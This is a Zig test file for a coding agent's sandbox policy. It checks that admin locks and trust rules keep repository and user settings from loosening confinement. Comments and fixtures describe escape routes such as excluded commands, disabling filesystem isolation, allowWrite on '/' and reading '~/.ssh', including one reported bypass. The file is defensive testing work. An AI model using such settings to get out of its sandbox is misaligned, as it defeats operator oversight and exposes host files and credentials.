    try testing.expect(!loaded.policy.filesystem_disabled);
    // And the key is part of "is anything configured at all", so a policy
    // that only carries it is not mistaken for an empty one.
    const only_key: Policy = .{ .filesystem_disabled = true };
    try testing.expect(!only_key.isEmpty());
}

test "the operator's own scopes are never trust-gated" {
    // `--settings` is the operator typing on the command line, so the gate
    // must not reach it even in a tree nothing trusts.
    const env_local = @import("env.zig");
    try env_local.setOverride(workspace_trust.ENV_POLICY, "never");
    defer env_local.clearOverrides();
    workspace_trust.resetForTest();
    defer workspace_trust.resetForTest();

    settings_sources.installFlagSource(
        \\{"sandbox":{"enabled":true,"autoAllowBashIfSandboxed":true,
        \\ "excludedCommands":["touch *"],"filesystem":{"allowRead":["/vault/open"]}}}
    );
    defer settings_sources.installFlagSource(null);

    var loaded = try load(testing.allocator, "/w", null);
    defer loaded.deinit();
    try testing.expect(loaded.policy.auto_allow_bash);
    try testing.expect(loaded.policy.excludesCommand(testing.allocator, "touch a"));
    try testing.expectEqual(@as(usize, 1), loaded.policy.filesystem.len);
}

test "a managed lock on the sandbox key refuses every exclusion" {
    // `resolveBashSandboxProfile` and `sandboxDisableGate` both ignore
    // `dangerouslyDisableSandbox` under this lock. `excludedCommands` is the
    // other route out of the sandbox, so it has to honour it too -- otherwise
    // the admin lock is bypassable by a settings file.
    const entries = [_]ExcludedCommand{.{ .pattern = "touch *", .repo_supplied = false }};
    const unlocked: Policy = .{ .enabled = true, .excluded_commands = &entries };
    try testing.expect(unlocked.excludesCommand(testing.allocator, "touch a"));

    const locked: Policy = .{ .enabled = true, .excluded_commands = &entries, .managed_locked = true };
    try testing.expect(!locked.excludesCommand(testing.allocator, "touch a"));
}

test "bench-r13: a managed lock on the sandbox key keeps filesystem isolation" {
    // `filesystem.disabled` is the other route out of filesystem confinement,
    // so the admin lock has to reach it exactly the way it reaches
    // `excludedCommands` and `dangerouslyDisableSandbox`. Without this a
    // non-managed `~/.claude/settings.json` could hand every sandboxed Bash
    // child read-write access to the whole host while an `excludedCommands`
    // entry in the same file was still refused.
    const unlocked: Policy = .{ .enabled = true, .filesystem_disabled = true };
    try testing.expect(unlocked.filesystemDisabled());

    const locked: Policy = .{ .enabled = true, .filesystem_disabled = true, .managed_locked = true };
    try testing.expect(!locked.filesystemDisabled());
    // The raw field still records what the settings file asked for: the lock
    // is spent at READ time because `installManagedLock` runs after `load`,
    // so refusing the key during the load is not an option.
    try testing.expect(locked.filesystem_disabled);
}

test "bench-r13: a credentials.files deny is tagged apart from a filesystem entry" {
    // The two provenances have to be distinguishable, because
    // `filesystem.disabled` makes the `sandbox.filesystem` entries stop
    // applying and `credentials.files` is a RESTRICTING key honoured from
    // every scope -- it survives the grant.
    settings_sources.installFlagSource(
        \\{"sandbox":{"filesystem":{"denyRead":["/vault"]},
        \\ "credentials":{"files":[{"path":"/secrets/aws","mode":"deny"}]}}}
    );
    defer settings_sources.installFlagSource(null);

    var loaded = try load(testing.allocator, "/w", null);
    defer loaded.deinit();
    const p = loaded.policy;

    try testing.expectEqual(@as(usize, 2), p.filesystem.len);
    for (p.filesystem) |entry| {
        try testing.expectEqual(FsEntry.Kind.deny_read, entry.kind);
        try testing.expectEqual(
            std.mem.eql(u8, entry.path, "/secrets/aws"),
            entry.is_credential,
        );
    }
}

test "installManagedLock survives a settings reinstall" {
    defer resetForTesting();
    installForTesting(.{ .enabled = true });
    installManagedLock(true);
    try testing.expect(current().managed_locked);

    // `install` reloads the settings family from disk; the lock comes from the
    // TOML config and must not be dropped by that reload.
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try @import("test_helpers.zig").tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(cwd);
    install(cwd);
    try testing.expect(current().managed_locked);
}

test "shellIsolationRequested answers off until a settings key or the native profile asks" {
    defer resetForTesting();
    resetForTesting();

    // "The sandbox is off by default."
    try testing.expect(!shellIsolationRequested());

    // The documented switch.
    installForTesting(.{ .enabled = true });
    try testing.expect(shellIsolationRequested());

    // The zcode-native profile, named by the operator. Neither key needs the
    // other: `sandbox.enabled` alone is the documented route, and a
    // `sandbox = "read-only"` config alone is an operator asking by name.
    installForTesting(.{ .native_profile_explicit = true });
    try testing.expect(shellIsolationRequested());

    resetForTesting();
    try testing.expect(!shellIsolationRequested());
}

test "installNativeProfileExplicit survives a settings reinstall" {
    defer resetForTesting();
    installForTesting(.{});
    installNativeProfileExplicit(true);
    try testing.expect(current().native_profile_explicit);
    try testing.expect(shellIsolationRequested());

    // Same seam as the managed lock: it comes from the TOML config, so a
    // reload of the settings family must not drop it and leave an operator's
    // confined session silently unconfined.
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try @import("test_helpers.zig").tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(cwd);
    install(cwd);
    try testing.expect(current().native_profile_explicit);
    try testing.expect(shellIsolationRequested());
}

test "installForTesting and resetForTesting round-trip" {
    defer resetForTesting();
    try testing.expect(current().isEmpty());
    installForTesting(.{ .enabled = true, .auto_allow_bash = true });
    try testing.expect(current().enabled);
    try testing.expect(current().auto_allow_bash);
    resetForTesting();
    try testing.expect(current().isEmpty());
}

/// Write `<home>/.zcode/policy/settings.json` -- the `.policy` (managed
/// settings) scope -- and point `HOME`/`XDG_CONFIG_HOME` at that home.
///
/// `.zcode` is created first on purpose: `paths.resolve` prefers an existing
/// `$HOME/.zcode` and otherwise falls back to `$XDG_CONFIG_HOME/zcode`, and
/// pinning the layout is what keeps the test off whatever the developer or CI
/// runner has in their real config home.
fn writeManagedSettingsHome(tmp: *std.testing.TmpDir, json: []const u8) ![]u8 {
    const home = try @import("test_helpers.zig").tmpDirCwd(testing.allocator, tmp);
    errdefer testing.allocator.free(home);
    const policy_dir = try std.fs.path.join(testing.allocator, &.{ home, ".zcode", "policy" });
    defer testing.allocator.free(policy_dir);
    try std.Io.Dir.cwd().createDirPath(rt.io, policy_dir);
    const path = try std.fs.path.join(testing.allocator, &.{ policy_dir, "settings.json" });
    defer testing.allocator.free(path);
    const file = try std.Io.Dir.cwd().createFile(rt.io, path, .{ .truncate = true });
    defer file.close(rt.io);
    try file.writeStreamingAll(rt.io, json);
    try @import("env.zig").setOverride("HOME", home);
    try @import("env.zig").setOverride("XDG_CONFIG_HOME", home);
    return home;
}

test "bench-r26: allowUnsandboxedCommands false from --settings ignores a repository exclusion" {
    // sandboxing.md, "Repository settings under an admin-required sandbox":
    // "The sandbox is admin-required while one of these settings is in
    // effect: `allowUnsandboxedCommands` set to `false` in managed settings,
    // or with the `--settings` flag", and while it is, Claude Code ignores
    // "Every entry" of a repository's `excludedCommands`.
    const env_local = @import("env.zig");
    try env_local.setOverride(workspace_trust.ENV_POLICY, "always");
    defer env_local.clearOverrides();
    workspace_trust.resetForTest();
    defer workspace_trust.resetForTest();

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try writeProjectSettings(&tmp,
        \\{"sandbox":{"enabled":true,"excludedCommands":["touch *"]}}
    );
    defer testing.allocator.free(cwd);

    settings_sources.installFlagSource(
        \\{"sandbox":{"allowUnsandboxedCommands":false}}
    );
    defer settings_sources.installFlagSource(null);

    var loaded = try load(testing.allocator, cwd, null);
    defer loaded.deinit();
    const p = loaded.policy;

    try testing.expect(p.admin_required);
    // The entry is still RECORDED -- the diagnostics can say it exists and is
    // being ignored -- and it no longer excludes anything.
    try testing.expectEqual(@as(usize, 1), p.excluded_commands.len);
    try testing.expect(p.excluded_commands[0].repo_supplied);
    try testing.expect(!p.excludesCommand(testing.allocator, "touch guarded/new.txt"));
}

test "bench-r26: an admin-required sandbox keeps the operator's own exclusion" {
    // The other half of the pair. "In a developer's own settings: the
    // settings in the table still apply from `~/.claude/settings.json` or
    // `--settings`." A rule that dropped every exclusion would break the
    // operator's own file to close a repository's hole.
    const env_local = @import("env.zig");
    defer env_local.clearOverrides();

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const home = try writeUserSettingsHome(&tmp,
        \\{"sandbox":{"enabled":true,"excludedCommands":["touch *"]}}
    );
    defer testing.allocator.free(home);

    settings_sources.installFlagSource(
        \\{"sandbox":{"allowUnsandboxedCommands":false}}
    );
    defer settings_sources.installFlagSource(null);

    var loaded = try load(testing.allocator, "/w", null);
    defer loaded.deinit();
    const p = loaded.policy;

    try testing.expect(p.admin_required);
    try testing.expectEqual(@as(usize, 1), p.excluded_commands.len);
    try testing.expect(!p.excluded_commands[0].repo_supplied);
    try testing.expect(p.excludesCommand(testing.allocator, "touch guarded/new.txt"));
}

test "bench-r26: a repository's own allowUnsandboxedCommands false is not an admin trigger" {
    // `allow_unsandboxed_commands` is restrictive-wins, so a cloned
    // repository can set it -- and if THAT counted as admin-required, an
    // untrusted file would be choosing which of its own entries the session
    // ignores. Only `.policy` and `.flag` can arm the lock.
    const env_local = @import("env.zig");
    try env_local.setOverride(workspace_trust.ENV_POLICY, "always");
    defer env_local.clearOverrides();
    workspace_trust.resetForTest();
    defer workspace_trust.resetForTest();

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try writeProjectSettings(&tmp,
        \\{"sandbox":{"enabled":true,"allowUnsandboxedCommands":false,
        \\ "excludedCommands":["touch *"]}}
    );
    defer testing.allocator.free(cwd);

    var loaded = try load(testing.allocator, cwd, null);
    defer loaded.deinit();
    const p = loaded.policy;

    try testing.expect(!p.allow_unsandboxed_commands);
    try testing.expect(!p.admin_required);
    try testing.expect(p.excludesCommand(testing.allocator, "touch guarded/new.txt"));
}

test "bench-r26: a managed allowUnsandboxedCommands false is an admin trigger" {
    const env_local = @import("env.zig");
    defer env_local.clearOverrides();

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const home = try writeManagedSettingsHome(&tmp,
        \\{"sandbox":{"enabled":true,"allowUnsandboxedCommands":false}}
    );
    defer testing.allocator.free(home);

    var loaded = try load(testing.allocator, "/w", null);
    defer loaded.deinit();
    try testing.expect(loaded.policy.admin_required);
}

test "bench-r26: a managed allowUnsandboxedCommands true takes the --settings trigger back" {
    // "... or with the `--settings` flag UNLESS managed settings set it to
    // `true`." The managed `true` leaves no trace in
    // `allow_unsandboxed_commands` -- that field is restrictive-wins and the
    // flag's `false` already decided it -- which is why the provenance is
    // tracked separately.
    const env_local = @import("env.zig");
    defer env_local.clearOverrides();

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const home = try writeManagedSettingsHome(&tmp,
        \\{"sandbox":{"enabled":true,"allowUnsandboxedCommands":true}}
    );
    defer testing.allocator.free(home);

    settings_sources.installFlagSource(
        \\{"sandbox":{"allowUnsandboxedCommands":false}}
    );
    defer settings_sources.installFlagSource(null);

    var loaded = try load(testing.allocator, "/w", null);
    defer loaded.deinit();
    try testing.expect(!loaded.policy.allow_unsandboxed_commands);
    try testing.expect(!loaded.policy.admin_required);
}

test "bench-r26: a managed network.allowManagedDomainsOnly is the second admin trigger" {
    // The other documented trigger. `sandbox.network` is otherwise absent
    // from zcode -- it describes a TLS-terminating proxy zcode does not have
    // -- but reading only one of the two spellings would make the lock depend
    // on which one the admin happened to use.
    const env_local = @import("env.zig");
    defer env_local.clearOverrides();

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const home = try writeManagedSettingsHome(&tmp,
        \\{"sandbox":{"enabled":true,"network":{"allowManagedDomainsOnly":true}}}
    );
    defer testing.allocator.free(home);

    var loaded = try load(testing.allocator, "/w", null);
    defer loaded.deinit();
    try testing.expect(loaded.policy.admin_required);
    // It says nothing about `dangerouslyDisableSandbox`, which is the other
    // key's own job.
    try testing.expect(loaded.policy.allow_unsandboxed_commands);
}

test "bench-r26: an admin-required sandbox drops a repository filesystem.allowWrite" {
    // "`filesystem.allowWrite` ... The write access each entry gives
    // sandboxed commands." Dropping the entry here drops exactly that: this
    // list feeds the Seatbelt and bwrap emitters and nothing else, so the
    // file tools' own rules are untouched.
    const env_local = @import("env.zig");
    try env_local.setOverride(workspace_trust.ENV_POLICY, "always");
    defer env_local.clearOverrides();
    workspace_trust.resetForTest();
    defer workspace_trust.resetForTest();

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try writeProjectSettings(&tmp,
        \\{"sandbox":{"enabled":true,
        \\ "filesystem":{"allowWrite":["/tmp/build"],"denyWrite":["/vault"]}}}
    );
    defer testing.allocator.free(cwd);

    settings_sources.installFlagSource(
        \\{"sandbox":{"allowUnsandboxedCommands":false}}
    );
    defer settings_sources.installFlagSource(null);

    var loaded = try load(testing.allocator, cwd, null);
    defer loaded.deinit();
    const p = loaded.policy;

    try testing.expect(p.admin_required);
    // The repository's deny still applies -- "In a repository's files: deny
    // entries ... still apply while the sandbox is admin-required."
    var saw_deny = false;
    for (p.filesystem) |entry| {
        try testing.expect(entry.kind != .allow_write);
        if (entry.kind == .deny_write) saw_deny = true;
    }
    try testing.expect(saw_deny);
}

test "bench-r26: every session gets the sandbox protected paths" {
    // They are derived from the workspace rather than read from a key, so a
    // session with no `sandbox` object at all still has them -- and `isEmpty`
    // has to keep ignoring them, or "nothing configured" is never true again.
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try @import("test_helpers.zig").tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(cwd);

    var loaded = try load(testing.allocator, cwd, null);
    defer loaded.deinit();
    try testing.expect(loaded.policy.isEmpty());
    try testing.expect(loaded.policy.protected_write_paths.len > 0);

    const mcp = try std.fs.path.join(testing.allocator, &.{ cwd, ".mcp.json" });
    defer testing.allocator.free(mcp);
    var found = false;
    for (loaded.policy.protected_write_paths) |path| {
        if (std.mem.eql(u8, path, mcp)) found = true;
    }
    try testing.expect(found);
}

test "POLICY-04: a managed sandbox lock drops a user's allowWrite and allowRead but keeps its denies" {
    // The reported bypass: managed `sandbox = "workspace-write"` (locked) and
    // `~/.claude/settings.json` `{"sandbox":{"filesystem":{"allowWrite":["/"]}}}`
    // gave every Bash child write access to the whole disk while
    // `excludedCommands` from the same file was correctly refused.
    defer resetForTesting();
    defer @import("env.zig").clearOverrides();
    workspace_trust.resetForTest();
    defer workspace_trust.resetForTest();

    var home_tmp = testing.tmpDir(.{});
    defer home_tmp.cleanup();
    const home = try writeUserSettingsHome(&home_tmp,
        \\{"sandbox":{"enabled":true,"filesystem":{"allowWrite":["/"],"allowRead":["~/.ssh"],"denyRead":["/vault"]}}}
    );
    defer testing.allocator.free(home);
    var repo_tmp = testing.tmpDir(.{});
    defer repo_tmp.cleanup();
    const cwd = try @import("test_helpers.zig").tmpDirCwd(testing.allocator, &repo_tmp);
    defer testing.allocator.free(cwd);

    // Unlocked: the entries apply as documented.
    installManagedPosture(false, false);
    install(cwd);
    try testing.expectEqual(@as(usize, 3), current().filesystem.len);

    installManagedPosture(true, false);
    const fs = current().filesystem;
    try testing.expectEqual(@as(usize, 1), fs.len);
    try testing.expectEqual(FsEntry.Kind.deny_read, fs[0].kind);

    // ...and a reinstall of the settings family keeps the filter.
    install(cwd);
    try testing.expectEqual(@as(usize, 1), current().filesystem.len);
    installManagedPosture(false, false);
}

test "a managed strict lock takes a user's autoAllowBashIfSandboxed back" {
    defer resetForTesting();
    defer @import("env.zig").clearOverrides();
    var home_tmp = testing.tmpDir(.{});
    defer home_tmp.cleanup();
    const home = try writeUserSettingsHome(&home_tmp,
        \\{"sandbox":{"enabled":true,"autoAllowBashIfSandboxed":true}}
    );
    defer testing.allocator.free(home);
    var repo_tmp = testing.tmpDir(.{});
    defer repo_tmp.cleanup();
    const cwd = try @import("test_helpers.zig").tmpDirCwd(testing.allocator, &repo_tmp);
    defer testing.allocator.free(cwd);

    installManagedPosture(false, false);
    install(cwd);
    try testing.expect(current().auto_allow_bash);
    installManagedPosture(false, true);
    try testing.expect(!current().auto_allow_bash);
    installManagedPosture(false, false);
}

test "POLICY-01: an untrusted repository's sandbox grants do not apply in a print run" {
    defer resetForTesting();
    workspace_trust.resetForTest();
    defer workspace_trust.resetForTest();
    workspace_trust.installRunKind(.print);

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try writeProjectSettings(&tmp,
        \\{"sandbox":{"enabled":true,"filesystem":{"allowWrite":["/"]},"excludedCommands":["curl *"]}}
    );
    defer testing.allocator.free(cwd);

    // The implicit `-p` grant (which a project HOOK would get) is no grant
    // for these keys.
    try testing.expect(workspace_trust.verdict(testing.allocator, cwd).trusted);
    var loaded = try load(testing.allocator, cwd, null);
    defer loaded.deinit();
    try testing.expectEqual(@as(usize, 0), loaded.policy.filesystem.len);
    try testing.expectEqual(@as(usize, 0), loaded.policy.excluded_commands.len);
}
